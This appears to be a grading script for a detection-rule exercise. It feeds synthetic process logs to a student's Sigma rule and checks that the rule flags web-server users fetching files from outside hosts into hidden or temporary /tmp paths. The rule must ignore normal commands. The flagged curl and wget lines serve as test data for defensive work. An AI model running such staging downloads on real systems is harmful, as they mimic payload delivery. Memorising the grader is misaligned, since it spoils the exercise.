r=/home/student/rules; d=$(mktemp -d); chmod 755 "$d"; n=0
[ -f $r/download.yml ] || { echo "I cannot find ~/rules/download.yml."; exit 1; }
row() { printf "{\"id\": \"%s\", " "$1"; shift; printf "%s}\n" "$*"; }
# ids that start with BAD must be found, and the others must not
got=""
try() { chmod 644 "$d/log"; got=$(setpriv --reuid student --regid student --init-groups env HOME=/home/student timeout 20 sigma-try --ids $r/download.yml "$d/log" 2>&1) || { echo "$got"; exit 1; }
  for id in $(grep -oE "\"id\": \"BAD[^\"]*" "$d/log" | cut -d"\"" -f4); do grep -qx "$id" <<< "$got" || { echo "It misses this one:"; grep "\"$id\"" "$d/log" | cut -d" " -f3-; exit 1; }; done
  for id in $(grep -oE "\"id\": \"ok[^\"]*" "$d/log" | cut -d"\"" -f4); do grep -qx "$id" <<< "$got" && { echo "It warns about this one, and it is normal:"; grep "\"$id\"" "$d/log" | cut -d" " -f3-; exit 1; }; done; true; }
proc() { row "$1" "\"time\": \"t\", \"host\": \"srv-01\", \"user\": \"$2\", \"parent\": \"$3\", \"program\": \"$4\", \"command\": \"$5\""; }
web() { row "$1" "\"time\": \"t\", \"address\": \"192.0.2.7\", \"method\": \"GET\", \"page\": \"$2\", \"status\": $3"; }
{ proc ok1 mia /bin/bash /usr/bin/ls "ls /tmp/"; proc ok2 leo /bin/bash /usr/bin/curl "curl https://lantern.example"; proc ok3 leo /bin/bash /usr/bin/wget "wget https://files.lantern.example/a.pdf"
  proc ok4 mia /bin/bash /usr/bin/cat "cat /tmp/list"
  proc BAD1 www /bin/sh /usr/bin/curl "curl -s http://192.0.2.9/x -o /tmp/.x"; proc BAD2 www /bin/sh /usr/bin/wget "wget http://a.example/y -O /tmp/y"; proc BAD3 mia /bin/bash /usr/local/bin/curl "curl a.example --output /tmp/deep/z"; } > "$d/log"
try; echo "It finds three new downloads into /tmp/ and ignores normal work."
